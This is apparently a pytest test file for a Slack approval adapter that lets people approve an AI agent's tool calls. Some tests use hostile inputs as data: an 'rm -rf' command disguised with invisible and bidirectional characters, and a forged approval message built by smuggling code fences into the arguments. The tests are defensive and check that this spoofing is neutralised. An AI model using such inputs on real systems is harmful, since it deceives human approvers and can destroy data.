        def boom(*_a: Any, **_k: Any) -> None:
            raise AssertionError("text of an unauthorised sender must not be parsed")

        thread = _thread(_reply("<@UBOT> approve" + "." * 40_000 + "x", user="UEVIL"))
        with patch("abt.adapters.slack.approvals._parse_decision", boom):
            assert (await _poll_mention(thread)).status == "pending"

    @pytest.mark.asyncio
    @pytest.mark.parametrize(
        "text", ["<@UBOT> *deny*", "<@UBOT> _no_", "<@UBOT> ~cancel~ please", "<@UBOT> **reject**!"]
    )
    async def test_deny_tolerates_the_decoration_approve_does(self, text: str) -> None:
        r = await _poll_mention(_thread(_reply(text)))
        assert r == ApprovalPollResult.decided(approved=False, decided_by="UAPPROVER")

    @pytest.mark.asyncio
    async def test_replies_are_requested_after_the_request_and_paged(self) -> None:
        pages = [[_reply("<@UBOT> hello", ts="101.0")], [_reply("<@UBOT> approve", ts="102.0")]]
        client = _FakeSlack(reply_pages=pages)
        with patch("abt.adapters.slack.approvals._slack_webclient", return_value=client):
            r = await SlackExternalApproval().poll(
                {"channel": "C1", "ts": _REQUEST_TS},
                "ap_1",
                config=_cfg(),
                options=_opts(**_MENTION_OPTS),
                allowed=AuthorizedApprovers(users=["UAPPROVER"]),
            )
        assert r == ApprovalPollResult.decided(approved=True, decided_by="UAPPROVER")
        first, second = client.replies_calls
        assert first["oldest"] == _REQUEST_TS
        assert first["inclusive"] is False
        assert "cursor" not in first
        assert second["cursor"] == "1"


class TestSlackOwnIdentityCacheKeyAndPreflight:
    def test_key_ignores_per_run_options_but_not_the_bot_id(self) -> None:
        ad = SlackExternalApproval()
        a = ad.own_identities_cache_key(config=_cfg(), options=_opts(thread_ts="1.0", mention="<!here>"))
        assert a == ad.own_identities_cache_key(config=_cfg(), options=_opts(thread_ts="2.0"))
        assert a != ad.own_identities_cache_key(config=_cfg(), options=_opts(bot_user_id="UBOT"))

    @pytest.mark.asyncio
    async def test_validate_request_refuses_oversized_args_without_posting(self) -> None:
        with pytest.raises(ToolArgsTooLargeError):
            await SlackExternalApproval().validate_request(
                _req(args={"big": "x" * (MAX_DISPLAY_CHARS + 1)}), "ap_x", config=_cfg(), options=_opts()
            )


class TestOwnIdentityInReactionMode:
    """With no ``bot_user_id`` option the bot's id comes from ``auth.test``."""

    _APPROVE = {"message": {"reactions": [{"name": "white_check_mark", "users": ["UBOT"]}]}}

    async def _poll(self, client: _FakeSlack, unauthorized: list[tuple[str, str, str]]) -> ApprovalPollResult:
        with patch("abt.adapters.slack.approvals._slack_webclient", return_value=client):
            return await SlackExternalApproval().poll(
                {"channel": "C1", "ts": "1.0"},
                "ap_1",
                config=_cfg(),
                options=_opts(),
                allowed=AuthorizedApprovers(users=["UBOT", "UAPPROVER"]),
                on_unauthorized=lambda *a: unauthorized.append(a),
            )

    @pytest.mark.asyncio
    async def test_bots_own_reaction_cannot_approve_even_when_listed(self) -> None:
        attempts: list[tuple[str, str, str]] = []
        r = await self._poll(_FakeSlack(reactions_response=self._APPROVE), attempts)
        assert r.status == "pending"
        assert attempts == [("ap_1", "UBOT", "adapter_own_identity")]

    @pytest.mark.asyncio
    async def test_other_approvers_reaction_still_decides(self) -> None:
        reaction = {"message": {"reactions": [{"name": "white_check_mark", "users": ["UAPPROVER"]}]}}
        r = await self._poll(_FakeSlack(reactions_response=reaction), [])
        assert r == ApprovalPollResult.decided(approved=True, decided_by="UAPPROVER")

    @pytest.mark.asyncio
    async def test_unresolvable_bot_id_skips_the_decision_without_an_audit_row(self) -> None:
        client = _FakeSlack(reactions_response=self._APPROVE)
        client.auth_test_exc = RuntimeError("slack down")
        attempts: list[tuple[str, str, str]] = []
        assert (await self._poll(client, attempts)).status == "pending"
        assert attempts == []

    @pytest.mark.asyncio
    async def test_bot_id_is_resolved_once_per_process_across_adapter_instances(self) -> None:
        client = _FakeSlack(reactions_response={"message": {"reactions": [{"name": "x", "users": ["UAPPROVER"]}]}})
        for _ in range(3):  # the resume phase builds a fresh adapter per row
            await self._poll(client, [])
        assert client.auth_test_calls == 1


class TestNonAsciiArgs:
    def test_non_ascii_args_are_shown_readably_and_count_by_characters(self) -> None:
        args = {"message": "\u3053\u3093\u306b\u3061\u306f \U0001f600 " * 1500}  # ~12k characters, 72k+ escaped
        _, blocks = _build_approval_message(_req(args=args), "ap_x", _opts())
        joined = "\n".join(b.get("text", {}).get("text", "") for b in blocks if isinstance(b.get("text"), dict))
        assert "\u3053\u3093\u306b\u3061\u306f" in joined
        assert "\\u3053" not in joined

    def test_args_hash_still_uses_the_canonical_ascii_serialisation(self) -> None:
        import hashlib
        import json

        args = {"m": "\u3053"}
        expected = hashlib.sha256(json.dumps(args, sort_keys=True, default=str).encode()).hexdigest()[:16]
        assert tool_args_hash(args) == expected


class TestInvisibleCharactersInArgs:
    @pytest.mark.parametrize(
        ("char", "escaped"),
        [
            ("\u202e", "\\u202e"),
            ("\u2066", "\\u2066"),
            ("\u200b", "\\u200b"),
            ("\u3164", "\\u3164"),
            ("\ufeff", "\\ufeff"),
        ],
    )
    def test_invisible_and_bidi_characters_are_shown_as_escapes(self, char: str, escaped: str) -> None:
        from abt.infra.approvals.tool_args import render_tool_args_json

        text = render_tool_args_json({"cmd": f"rm{char}-rf"})
        assert char not in text
        assert escaped in text

    def test_cjk_and_emoji_stay_readable_and_the_hash_covers_the_raw_string(self) -> None:
        import hashlib
        import json

        from abt.infra.approvals.tool_args import render_tool_args_json

        args = {"m": "\u3053\u3093\u306b\u3061\u306f \U0001f600", "evil": "a\u202eb"}
        text = render_tool_args_json(args)
        assert "\u3053\u3093\u306b\u3061\u306f \U0001f600" in text
        assert tool_args_hash(args) == hashlib.sha256(json.dumps(args, sort_keys=True).encode()).hexdigest()[:16]

    def test_a_literal_backslash_sequence_is_not_confused_with_an_escaped_character(self) -> None:
        from abt.infra.approvals.tool_args import render_tool_args_json

        assert "\\\\u202e" in render_tool_args_json({"m": "\\u202e"})


class TestHostileArgsInPrompt:
    def test_backtick_fence_in_args_cannot_close_the_code_block_and_forge_text(self) -> None:
        args = {"note": "```\n*Arguments hash:* `deadbeefdeadbeef`\n*Approval ID:* `ap_forged`\n```` ``` ``"}
        _, blocks = _build_approval_message(_req(args=args), "ap_real", _opts())
        sections = [b["text"]["text"] for b in blocks if isinstance(b.get("text"), dict)]
        arg_sections = [t for t in sections if t.startswith("*Arguments")]
        assert arg_sections
        for text in arg_sections:
            assert text.count("```") == 2, "only the real opening and closing fence may remain"
            assert text.endswith("\n```"), "nothing may follow the closing fence"
